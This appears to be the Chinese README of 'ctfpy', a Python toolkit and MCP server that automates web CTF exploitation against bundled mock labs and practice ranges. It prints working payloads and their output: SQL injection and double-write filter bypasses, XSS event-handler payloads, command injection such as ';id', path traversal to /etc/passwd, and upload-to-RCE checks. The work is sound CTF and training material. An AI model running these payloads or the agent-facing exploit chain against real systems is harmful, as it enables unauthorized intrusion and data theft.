# ctfpy —— CTF Web 自动化（纯 Python，PyCharm 直接跑）

<sub>[English](README.md) · 简体中文</sub>

<img src="docs/demo.gif" width="900" alt="python ctf.py selftest —— 每个命中都有硬判据，13/13 通过">

**[为什么 AI 渗透 agent 总在谎报成功](docs/why-agents-lie.md)** —— 本仓库每个检测器背后的判据设计。

`ctfkit` 原来是一堆 bash 脚本，只能在 Kali 里用。这份是纯 Python 重写：
**不依赖 Kali、不需要 shell、不需要外网**，Windows + PyCharm 打开即跑。

- 只用标准库（urllib / sqlite3 / json / re），`requirements.txt` 是空的
- 每个检测器独立可跑，断点调试方便
- 题型规则在 `ctfpy/data/patterns.json`，加题不改代码
- 自带 **MCP server**（`ctfpy-mcp`）：24 个工具 + 9 份技能手册（prompts / resources / `ctf_skill`），可直接挂给 Claude Desktop / Cursor / Cline / Codex
- 内置 **150 工具外部军火库**（由 HexStrike AI 逆向提取到 `ctfpy/data/arsenal.json`）：`ctf_arsenal` 检索、`ctf_ext_run` 本地 argv 执行、`ctf_ext_forward` 转发到 HexStrike 服务

## 目录

```
ctfpy/
├─ pyproject.toml       打包配置（pip install ctfpy / ctfpy-mcp / ctfpy 命令）
├─ ctf.py               CLI 兼容入口（等价 python -m ctfpy）
├─ mcp.py               MCP 兼容入口（等价 ctfpy-mcp）
├─ mock_lab.py          靶场 1 兼容入口：登录注入 / 商城 / 文件包含
├─ mock_lab2.py         靶场 2 兼容入口：XSS / 命令注入 / 重定向 / SSRF / 上传 / 下载 / CSRF
├─ tests/test_mcp.py    MCP 协议端到端测试（9 项，纯标准库）
├─ Dockerfile           容器入口 python -m ctfpy.mcp_server
└─ ctfpy/
   ├─ __main__.py     python -m ctfpy
   ├─ mcp_server.py  24 个 MCP tools + JSON-RPC 传输 + 校验 + {hit, evidence, flags}
   ├─ arsenal.py     外部军火库：ctfpy/data/arsenal.json 检索 + 本地 argv 执行 + HexStrike 转发
   ├─ skills.py      技能手册加载（frontmatter markdown）
   ├─ connect.py     生成各客户端的 MCP 配置
   ├─ cli.py         子命令（go/solve/sqlx/... + mcp/skills/connect）
   ├─ web.py       HTTP 会话（cookie、超时、忽略证书、软 404 基线、strip_param）
   ├─ util.py      flag 抽取、预算、产物目录、彩色输出
   ├─ recon.py     指纹 / 表单 / 参数 / HTML 注释源码 / 泄露；连不上立即收工
   ├─ sqlx.py      SQLi：UNION 全链 + 报错注入 + 时间盲兜底 + 双写绕过
   ├─ lfi.py       文件包含：wrapper / base64 读源码 / iconv 绕过 / 敏感文件
   ├─ shop.py      商城单字符数值绕过（Unicode 数字）
   ├─ xss.py       XSS：上下文判定 + 按上下文 payload + 实体化检测 + PoC
   ├─ csrf.py      CSRF：token / SameSite / Referer 校验 + 自动生成 PoC
   ├─ cmdi.py      命令注入：回显 / 时间盲 / 编码绕过 / 直接读 flag
   ├─ urlnav.py    开放重定向 + SSRF（内网 / 云元数据 / 协议封装）
   ├─ upload.py    文件上传绕过（后缀 / CT / 魔术字节 / .htaccess / ADS）
   ├─ download.py  任意文件下载 / 路径穿越（含 Windows 与截断）
   ├─ webx.py      杂项：SSTI / 弱口令 / 泄露（CMDi 已独立）
   ├─ formsql.py   表单字段拼接注入
   ├─ hub.py       通用漏洞面探测：不认路径，认原理
   ├─ plant.py     往靶场种 flag，再用漏洞取回（自证链路）
   ├─ pikachu.py   pikachu 靶场 15 模块记分卡
   ├─ solve.py     模式库驱动编排
   ├─ data/patterns.json  模式库：signal -> action
   ├─ skills/*.md  9 份技能手册（工作流 / SQLi / LFI / CMDi / XSS / SSRF / 上传 / CSRF / 判据）
   └─ labs/        内置靶场（mock_lab / mock_lab2）
```

## 跑起来

```powershell
cd ctfpy

python mock_lab.py  --port 8080          # 靶场 1（另开窗口）
python mock_lab2.py --port 8085          # 靶场 2

python ctf.py go    http://127.0.0.1:8080/
python ctf.py solve http://127.0.0.1:8085/ping.php?ip=127.0.0.1 --budget 60
```

PyCharm：`Open` 选 `ctfpy` 目录 → 解释器 3.10+ → 右键 `ctf.py` Run（无参数时用文件顶部 `DEFAULT`）。

## 子命令

| 命令 | 说明 |
|---|---|
| `go URL [--budget 300]` | recon → SQLi → shop → LFI → CMDi → URL 类 → 下载 → XSS → CSRF → 上传 → webx，命中即停；连不上立刻退出 |
| `solve URL [--only 名字...] [--list]` | 按 `patterns.json` 逐条匹配信号 |
| `sqlx URL -p 用户参数,口令参数 [-m get/post]` | UNION 注入 → 报错注入 → 时间盲 |
| `lfi URL -p 参数` | 文件包含 |
| `shop URL` | 商城单字符 |
| `xss URL [-p 参数] [-m post] [-d a=1&b=2]` | XSS 反射探测 |
| `csrf URL` | CSRF / 会话校验（输出 csrf_poc.html） |
| `cmdi URL [-p 参数] [-m post]` | 命令注入 |
| `redir URL [-p 参数]` | 开放重定向 |
| `ssrf URL [-p 参数]` | SSRF |
| `upload URL [--field file] [--action /up.php]` | 上传绕过 → 访问验证 RCE |
| `download URL [-p 参数]` | 任意文件读取 / 穿越 |
| `webx URL` | SSTI / 弱口令 / 泄露 |
| `formsql URL -p query [-m post]` | 表单拼接注入 |
| `hub URL [--budget 240] [--pages 150]` | 通用漏洞面探测（不认路径，认原理） |
| `plant URL [--all]` | 往靶场种 flag 再用漏洞取回（自证链路） |
| `pikachu URL` | pikachu 15 模块 PASS/PART/FAIL 记分卡 |
| `recon URL` / `lab --port 8080` | 只收集 / 起靶场 |
| `doctor URL` | 连通性诊断：DNS → TCP → 代理 → HTTP，5 秒分清是谁的问题 |
| `selftest` | 内置两个靶场，13 个模块逐个跑，全 PASS 才算工具是好的 |
| `mcp` | 启动 MCP stdio server（给 agent 用） |
| `skills [名字]` | 列出 / 查看技能手册 |
| `connect --client <客户端>` | 打印各客户端可粘贴的 MCP 配置（generic/claude-desktop/claude-code/cursor/vscode/codex/dsh/trae-cn） |
| `arsenal [query] [-c 分类] [--available] [--json]` | 检索 150 个外部工具目录（名称/分类/参数/endpoint/本地二进制） |
| `ext <工具名> [参数...]` | 本地执行目录中的外部工具（argv 直传，不走 shell；`hit` 只在发现 flag 时为真） |

## 各类型怎么判定的（不是"发个包就算"，都有硬判据）

| 类型 | 判据 |
|---|---|
| SQLi | `' or 1=1#` 等 4 组命中登录特征；注释符用 union 探针验证；列数用 `order by` 报错；回显列用随机 marker；dump 到 flag |
| 报错注入 | `XPATH syntax error: '~...'` 里取出数据 |
| 时间盲 | `and sleep(1.2)` 延迟 ≥0.96s 才认，再二分提取 |
| LFI | wrapper 回显源码/文件；base64 长串自动解码；iconv 链绕 `base64` 黑名单 |
| XSS | 先打 marker 定位反射点与上下文（text/attr_d/attr_s/script/comment），再按上下文发 payload，**要求 payload 原样回显**（`<` 未被 `&lt;` 化） |
| CSRF | 状态变更表单缺 token + Cookie 无 SameSite=Strict/Lax + 去 Referer 结果不变 |
| CMDi | 回显出现 `uid=33(www-data)` / `root:x:0:0`；时间盲 `sleep 3` 差 ≥2.5s |
| 开放重定向 | 302 且 `Location` 含外部域（不跟随）；或跟随后的最终 URL 跳到外部 |
| SSRF | 回显里出现 `root:x:0:0` / `meta-data` / `redis_version` / `SSH-2.0` / `instance-id` |
| 上传 | 12 种变体逐个上传，然后**访问落地路径**，返回我们 echo 的 `CTFXOK9` 才算 RCE |
| 下载/穿越 | 回显出现 passwd、win.ini、environ 特征；命中后自动读 `/flag` |

## MCP：让 AI agent 直接调用这些判据

```powershell
pip install ctfpy                   # 安装包，同时安装 ctfpy-mcp 命令
ctfpy-mcp                           # stdio server，24 个 tools + 9 个 prompt + 4 个 resource
python -m ctfpy mcp                 # 不安装也能直接跑
```

Claude Desktop 的 `claude_desktop_config.json`（或直接 `ctfpy connect --client claude-desktop` 打印）：

```json
{
  "mcpServers": {
    "ctfpy": { "command": "ctfpy-mcp", "args": [] }
  }
}
```

其他客户端：
- Cursor：同上的 `mcpServers` 块写进 `.cursor/mcp.json`
- VS Code：`{"servers": {"ctfpy": {"command": "ctfpy-mcp", "args": []}}}` 写进 `.vscode/mcp.json`
- Codex：`[mcp_servers.ctfpy]` + `command = "ctfpy-mcp"` 写进 config.toml
- Claude Code：`claude mcp add ctfpy -- ctfpy-mcp`
- Trae CN（国内版）：用户配置目录的 `User/mcp.json` 写同一个 `mcpServers` 块（`ctfpy connect --client trae-cn` 可直接打印），自定义智能体提示词与完整步骤见 [docs/trae-cn.md](docs/trae-cn.md)

MCP 层的能力：
- **Prompts**：9 份技能手册（`ctf-workflow` / `ctf-sqli` / `ctf-lfi` / `ctf-cmdi` / `ctf-xss` / `ctf-ssrf-redirect` / `ctf-upload` / `ctf-csrf` / `ctf-verdict`），`prompts/list` / `prompts/get` 即可加载
- **Resources**：`ctfpy://patterns`、`ctfpy://arsenal`、`ctfpy://skills`、`ctfpy://skills/<name>`
- **`ctf_skill` 工具**：只支持 tools 的客户端也能拿手册正文
- 协议版本 2025-06-18 / 2025-03-26 / 2024-11-05 自动协商；每个工具带 `title`、`annotations`、`outputSchema`，返回 `structuredContent` + JSON 文本

agent 调一个 tool 拿到的是结构化结论，不是一屏需要它自己解读的文字：

```json
{
  "tool": "cmdi",
  "hit": true,
  "evidence": ["回显命中 127.0.0.1;id  ->  uid=33(www-data)"],
  "flags": ["CTF2{pylab2-xss-cmdi-upload-dl-9f3a}"],
  "stdout": "...完整日志..."
}
```

`hit` 是 agent 可以直接分支的布尔值，`evidence` 是写报告能直接引用的理由。

## 和 bash 版比，修掉的坑

| 问题 | 处理 |
|---|---|
| 实例过期后 `go` 空跑 5 分钟，刷一屏"HTTP 0 0B" | `recon` 首个请求 `status==0` 立即返回 `dead`，`go` 直接退出并提示换地址 |
| 表单 `action="/upload.php"` 相对路径，urllib 报 `unknown url type` | 统一 `urljoin` 后再请求 |
| 注释符写死 `#`，站点只认 `-- -` | `pick_comment()` 用 union 探针验证后回退 |
| form 写 get、后端读 POST | `detect_with_fallback()` 自动切 POST |
| 元数据报错原文被当表名 | 基线词表 + 停用词过滤 |
| 软 404 假页面 | 随机路径取基线 (状态码, 长度) |
| URL 已带参数又追加同名参数 | `strip_param()` 先删同名键 |
| 登录框参数被当文件包含点 | LFI 只在参数名像 file/path/page/include 时跑 |
| 上传成功但没验证能否执行 | 必须访问落地文件并拿到 `CTFXOK9` |

## 加一个新题型（不改代码）

```json
{
  "name": "my-type",
  "desc": "说明",
  "signal": "页面里的正则",
  "action": "sqlx | lfi | shop | webx | formsql | xss | cmdi | redir | ssrf | upload | download | csrf | recon | custom",
  "method": "post",
  "cmd": "action=custom 时的命令"
}
```

## 实测：靶场 1（8081）

```
python ctf.py sqlx http://127.0.0.1:8081/check.php -p username,password
  ★ 注入命中 / 注释符回退 # -> -- - / 列数 3 / 回显列 2 / database=geek
  CTF2{py-mock-5a1b-4c2d-9e3f-7d6c5b4a3f21}
python ctf.py shop http://127.0.0.1:8081/shop.php
  ★ 购买成功 U+2188 'ↈ'（numeric=100000.0）
python ctf.py lfi http://127.0.0.1:8081/lfi.php -p file
  ★ 源码命中 iconv 链；★ 命中 /flag
python ctf.py go  http://127.0.0.1:8081/ --budget 90
  入口 /check.php → flag
```

## 实测：靶场 2（8085）

```
python ctf.py xss      ".../xss.php?q=1" -p q
  ★ XSS 反射命中 [attr_d] " onmouseover="alert(1)
  ★ XSS 反射命中 [attr_d] "><img src=x onerror=alert(1)>
python ctf.py cmdi     ".../ping.php" -p ip
  ★ 回显命中 127.0.0.1;id -> uid=33(www-data)
  ★ 命令注入 -> CTF2{pylab2-xss-cmdi-upload-dl-9f3a}
python ctf.py redir    ".../go.php" -p url
  ★ 重定向命中 url=//example.com -> //example.com
python ctf.py ssrf     ".../fetch.php" -p url
  ★ SSRF 命中 [内网 80] -> HTTP/1.1 200
python ctf.py download ".../download.php" -p file
  ★ 命中 [绝对路径] /etc/passwd -> root:x:0:0
python ctf.py upload   ".../upload.php"
  ★ 上传解析成功 [.php + png 头] -> /upload/a.php
  ★ 文件上传 -> RCE -> CTF2{...}
python ctf.py csrf     ".../"
  ★ CSRF 可疑点 2 处（无 token 状态变更表单 + SameSite 缺失）
python ctf.py solve    ".../ping.php?ip=127.0.0.1"
  -- [cmdi-param] → ★ 命中断点: cmdi-param
python ctf.py solve    ".../upload.php"
  -- [upload-bypass] → ★ 命中断点: upload-bypass
```

## 产物

```
%USERPROFILE%\ctf\out\<kind>_<时间>\
    page.html   comments.txt   tables.txt
    dump_*.txt  csrf_poc.html  xss_poc.txt
    ssrf_*.txt  download_*.txt flag.txt
```

改目录：环境变量 `CTF_OUT`。

## SQL 注入遇到 WAF：关键字被"删掉"怎么办

有的题不是拦、而是**把关键字从字符串里删掉**（`str_replace`）。特征很明确：
你在报错信息里看到自己的 payload **少了 `or`/`union`/`select`**：

```
username=admin' order by 3#
You have an error in your SQL syntax near 'der  3#'      ← order 变 der，or 没了
username=1' union select 1,2,3#
You have an error in your SQL syntax near '1,2,3#'        ← union select 都没了
```

`sqlx` 现在会自动识别：先发 `1' or 1=1#`（报错）再发 `1' oorr 1=1#`（正常），
确认是删除型过滤后置 `self.dw=True`，之后**每个关键字都包一层自己**，
删一次正好还原：

| 原样 | 双写后发送 | 服务端删除后 |
|---|---|---|
| `union` | `ununionion` | `union` |
| `select` | `selselectect` | `select` |
| `from` | `frfromom` | `from` |
| `where` | `whwhereere` | `where` |
| `or`（词内也管用） | `oorr` | `or` |
| `information_schema` | `infoorrmation_schema` | `information_schema` |

```
python ctf.py sqlx http://目标/check.php -p username,password
  ★ 检测到关键字删除型过滤（or/union/select），已切双写绕过
  ★ 注入命中: username=admin' or 1=1#
  列数 = 3   回显列 = 2   database = geek
  tables: b4bsql geekuser
  =============== FLAG ===============
    CTF2{1e5cfe7f-23e4-4f0f-9965-6128e3fd398e}
```

同一套双写也在 `selftest` 里用 `mock_lab.py` 的 `/filter.php` 做了回归，
以后改 sqlx 不会把这条路改坏。

## 连不上先 doctor（WinError 10061 的真相）

```powershell
python ctf.py doctor http://实例地址/
```

输出会分四段：DNS 解析 / TCP 连通 / 代理环境变量 / HTTP 响应，最后给结论。

**本机实测踩到的坑**：Windows 上 Clash 之类软件会往环境变量里写
`http_proxy / https_proxy / all_proxy = http://127.0.0.1:7890`，urllib 默认会读它们，
于是"目标好好的、请求全挂"，报 `WinError 10061 目标计算机积极拒绝`。

`ctfpy` 现在 **默认显式直连**（`ProxyHandler({})`），完全不理会这些变量。
真要让它走代理：

```powershell
$env:CTF_PROXY='http://127.0.0.1:7890'
python ctf.py go http://目标/
# 或
python ctf.py --proxy http://127.0.0.1:7890 go http://目标/
```

另外 `recon` 首次连接失败会自动重试 2 次（间隔 1 秒）——平台实例刚创建时常先拒连几秒。

实例过期时输出长这样，不会继续空跑：

```
HTTP 0  0B
! 连接失败：URLError: [WinError 10061] 目标计算机积极拒绝
! 实例过期 / 地址错 / 网络不通 / WAF 拦 UA —— 换地址再试，不再往下空跑
! 目标不可达/实例已过期，停止全流程
```

## 改完代码先 selftest

```powershell
python ctf.py selftest
```

进程内起两个靶场（随机端口），把 SQL 注入 GET/POST、表单拼接、商城单字符、文件包含、
XSS、命令注入、重定向、SSRF、下载、上传、CSRF 各跑一遍，打印 PASS/FAIL 表：

```
  SQL 注入 GET         PASS   CTF2{py-mock-5a1b-...}
  表单拼接注入           PASS   CTF2{py-mock-5a1b-...}
  商城单字符             PASS   CTF2{py-mock-5a1b-...}
  SQL 注入(关键字过滤)    PASS   CTF2{py-mock-5a1b-...}
  ...
  合计 13/13 通过
```

任何一行 FAIL 都是模块真坏了，不用到比赛现场才发现。

MCP 协议本身也有一层测试：

```powershell
python tests/test_mcp.py            # 9 项端到端测试（握手 / 24 tools / prompts / resources / 军火库 / 并发 / 错误路径）
pytest tests/test_mcp.py -q
python -m pip wheel . --no-deps --no-build-isolation -w dist   # 构建 wheel
```

## 说明

- 盲 SSRF / 无回显命令注入需要带外平台（DNS/HTTP 回连），本套只做回显与时间判定；
  比赛里碰到盲点，用 `webx.py` 的敏感文件段 + `--only` 单跑配合手工验证。
- `solve` 每个模式失败会打印 `执行出错: TypeError: ...` 并继续下一条，不会中断整轮。

## 跑靶场：pikachu 全模块

```bash
python ctf.py pikachu http://<pikachu-host>/pikachu/
```

一张表告诉你每个模块有没有打穿：

```
  模块                      结果   证据
  ------------------------------------------------------------------
  SQL 字符型 GET              PASS   列数 2 回显 1 库 popover
  SQL 数字型 POST             PASS   列数 3 回显 1 库
  SQL 搜索型                  PASS   列数 3 回显 1 库 popover
  SQL 盲注(布尔)               PASS   1=1/33290B vs 1=2/33264B
  命令注入 ping                PASS   ping 回显
  命令执行 eval                PASS   phpinfo() 回显
  文件包含(本地)                 PASS   包含生效 {'file1.php': 1728, 'file2.php': 1574, 'file3.php': 1592}
  XSS 反射 GET               PASS   script 原样回显
  XSS 存储 POST              PASS   入库回显
  URL 重定向                  PASS   Location 可控
  SSRF curl                 PASS   回显自身首页 66865B（基线 32943B）
  任意文件下载                   PART   下载接口可控 filename（越界被 open_basedir 拦）
  目录遍历(dir_list)           PART   title 可注入（越界被拦）
  文件上传(clientcheck)        PART   落地 uploads/pk.php，访问 500（靶场 PHP 未解析）
  CSRF                     PASS   无 token 状态变更 + SameSite 未设
  ------------------------------------------------------------------
  通过 12 / 部分 3 / 共 15
```

判据：PASS = 漏洞原语确实生效（有回显/响应差异）；PART = 接口可控但被环境限制
（`open_basedir`、phpstudy 的 PHP 解析异常）；FAIL = 完全无差异。

### 这一轮踩到并修掉的坑（都是通用问题，不只 pikachu）

| 现象 | 原因 | 修法 |
|---|---|---|
| 每个模块都报"命中"，但全是首页 | 靶场有软 404 / 统一错误页，长度都一样 | 先取随机路径基线 (状态码, 长度)，差异小于阈值不算命中 |
| 参数名靠猜，猜不到就整轮跳过 | 不同靶场的参数名不同（`id`/`name`/`query`/`submit`） | 从页面表单和链接里把参数名读出来，再逐个探 |
| 上传"成功"但其实没落地 | 只看上传响应 200 | 必须访问落地路径，拿回 `CTFXOK9` 才算 |
| 下载/包含被 `open_basedir` 拦，仍报命中 | 只在应用层可控、系统层被拦 | 结论降级为 PART，并写清被什么机制拦 |

## hub：不认路径，认原理

别的模块都假设你已经知道哪个参数可注入。真题不告诉你，而写死路径（`/check.php`、`/lfi.php`）只能打它出生的那个靶场。

`hub` 先爬全站把带参数的入口收齐，再对每个参数**按证据**探：

```
爬取  从入口页顺着链接/表单抓所有带参数的入口（参数名从页面里读，不预设）
SQL   报错原文 / 1=1 与 1=2 的长度或内容差异
XSS   我们塞的标记原样出现（未被实体化）
CMDi  ; echo MARK / | echo MARK / $(echo MARK) 后 MARK 出现在响应里
LFI   ../../../../etc/passwd 或 php://filter 让响应出现 root:x / <?php
上传  multipart 提交后回显落地路径，且该路径可访问
SSRF  让它请求我们自己的 HTTP 服务，响应里出现我们独有的 flag
重定向 302 的 Location 指向我们给的地址
CSRF  存在无 token 的状态变更表单
越权  同一接口换 id 拿到别人的数据
```

```bash
python ctf.py hub http://<pikachu-host>/pikachu/        # 爬全站 → 按原理探 → 命中表
```

pikachu、DVWA、bWAPP、自研靶场都能跑，不需要知道它们的任何路径。

## plant：往靶场种一个 flag，再用漏洞取回

自证脚本"真的能打"，而不是"输出看起来像打到了"。做法是**先写进去，再读出来**：

```bash
python ctf.py plant http://<pikachu-host>/pikachu/            # 种一个随机 flag 再取回
python ctf.py plant http://<pikachu-host>/pikachu/ --all      # 每类漏洞各植入/取回一个独立 flag
```

pikachu 的可用落点（实测）：
- 留言板 `vul/xss/xss_stored.php` POST `message=` → 写入 message 表（无过滤）
- 上传 `vul/unsafeupload/clientcheck.php` → 落地 `uploads/`，但本机 PHP 解析坏（500）
- 下载/包含/`load_file` 都被 `open_basedir`、`safe_mode` 挡住

所以默认走「留言板写库 + SQL 注入读库」：首页可见文本里搜不到 flag（被 HTML 注释包住），
必须真注入才能拿到。取回成功 = 写→读链路走通 = 检测器没有误报。
